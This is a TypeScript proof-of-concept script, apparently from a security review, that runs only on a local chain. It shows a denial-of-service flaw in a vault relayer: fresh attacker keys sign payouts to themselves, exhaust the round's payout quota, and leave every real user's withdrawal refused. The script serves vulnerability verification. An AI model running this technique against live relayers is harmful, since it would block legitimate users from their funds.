// P2-M-04 recheck: signed payouts prove only that the caller holds the destination's key, not that the destination is
// in the round. Run on the stack stuck-refund.mts left on the node (same addresses), relayer in-process with the BSC
// TESTNET limits and proof-of-work bits (relayerConfig(97)) but the local node as chain. Local only.
//   cd services && npx tsx ../review/challenge/phase2/relayer-dos.mts --port 8600
import type { Address, Hex } from 'viem';
import { createRequire } from 'node:module';
const req = createRequire(new URL('../../../services/package.json', import.meta.url));
const viem = req('viem') as typeof import('viem');
const { privateKeyToAccount, generatePrivateKey } = req('viem/accounts') as typeof import('viem/accounts');
import { getNetwork, localAccount, publicClientFor, sdkFor, walletClientFor } from '../../../services/lib/network.ts';
import { send } from '../../../services/lib/tx.ts';
import { vaultAbi } from '../../../services/lib/abi.ts';
import { openProfileTypedData, profileAccount, profileKeyFromSignature, withdrawalAccount, withdrawalKey } from '../../../services/lib/profile.ts';
import { payoutTypedData, solvePow } from '../../../services/lib/relayerProtocol.ts';
import { relayerConfig } from '../../../services/relayer/config.ts';
import { Relayer } from '../../../services/relayer/core.ts';
import { warpTo } from '../../../services/dev/local.ts';

const net = getNetwork('local');
const pc = publicClientFor(net);
if ((await pc.getChainId()) !== 31337) throw new Error('local only');
const VAULT = '0x9fE46736679d2D9a65F0992F2272dE9f3c7fa6e0' as Address;
const CUSDC = '0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512' as Address;
if ((await pc.getCode({ address: VAULT })) === undefined) throw new Error('run stuck-refund.mts first on this node');
const relayerAcc = localAccount(1);
const sender = { publicClient: pc, walletClient: walletClientFor(net, relayerAcc), account: relayerAcc };
const config = relayerConfig(97, {}, {});
const log = { info: () => {}, warn: () => {}, debug: () => {}, error: console.error } as any;
const relayer = new Relayer({ sender, config, vault: VAULT, cUSDC: CUSDC, refuse: [VAULT, CUSDC], sdk: () => sdkFor(net, pc, sender.walletClient), log });

// A new withdrawal round with 3 real requests (P1, P2, P3 of stuck-refund.mts have balances left).
const prof = await Promise.all([2, 3, 4].map(async (i) => {
  const w = localAccount(i);
  const key = await profileKeyFromSignature(await w.signTypedData(openProfileTypedData(31337, VAULT)), { wallet: w.address, chainId: 31337, vault: VAULT });
  const a = profileAccount(key);
  const wc = walletClientFor(net, a);
  return { key, a, s: { publicClient: pc, walletClient: wc, account: a }, sdk: await sdkFor(net, pc, wc) };
}));
for (const [k, p] of prof.entries()) {
  const d = withdrawalAccount(p.key, 1).address;
  const e = await p.sdk.encrypt({ values: [{ type: 'euint64', value: 1_000_000n }, { type: 'eaddress', value: d }], contractAddress: VAULT, userAddress: p.a.address });
  await send(p.s, { address: VAULT, abi: vaultAbi, functionName: 'requestWithdrawal', args: [e.encryptedValues[0], e.encryptedValues[1], false, e.inputProof] });
  void k;
}
const [, id] = (await pc.readContract({ address: VAULT, abi: vaultAbi, functionName: 'currentWithdrawalRound', args: [false] })) as readonly [boolean, bigint];
const info = (await pc.readContract({ address: VAULT, abi: vaultAbi, functionName: 'withdrawalRound', args: [id] })) as { openedAt: bigint; slots: number };
await warpTo(net.rpcUrl, pc, info.openedAt + 3601n);
await send(sender, { address: VAULT, abi: vaultAbi, functionName: 'closeWithdrawalRound', args: [false] });
console.log(`withdrawal round ${id} closed with ${info.slots} real slots; testnet limits: slots + ${config.payoutSlackPerRound} payouts per round, PoW ${config.powBitsPayout} bits (signed)`);

const signedPayout = async (pk: Hex, destination: Address) => {
  const acct = privateKeyToAccount(pk);
  const signature = await acct.signTypedData(payoutTypedData(31337, VAULT, id, destination));
  const pow = await solvePow(relayer.challenge('payout', destination));
  return relayer.payout({ round: id.toString(), destination, signature, pow }).then(() => 'paid', (e: any) => `refused ${e.status ?? ''}: ${e.message}`);
};
// The attacker: fresh keys, each signs a payout to itself (not a destination of the round).
const t0 = Date.now();
let fake = 0;
for (let i = 0; i < info.slots + config.payoutSlackPerRound; i++) {
  const pk = generatePrivateKey();
  const r = await signedPayout(pk, privateKeyToAccount(pk).address);
  if (r === 'paid') fake++;
}
console.log(`attacker: ${fake} signed payouts to random addresses accepted and paid for by the relayer (${Date.now() - t0} ms incl. PoW and txs)`);
// The real users now try.
let blocked = 0;
for (const p of prof) {
  const k = withdrawalKey(p.key, 1);
  const r = await signedPayout(k, privateKeyToAccount(k).address);
  console.log(`  real destination: ${r}`);
  if (r.startsWith('refused 429')) blocked++;
}
for (const p of prof) p.sdk.terminate();
relayer.stop?.();
console.log(blocked === prof.length ? 'DoS: every real payout of the round is refused by the relayer' : `blocked ${blocked}/${prof.length}`);
process.exit(blocked === prof.length ? 0 : 1);
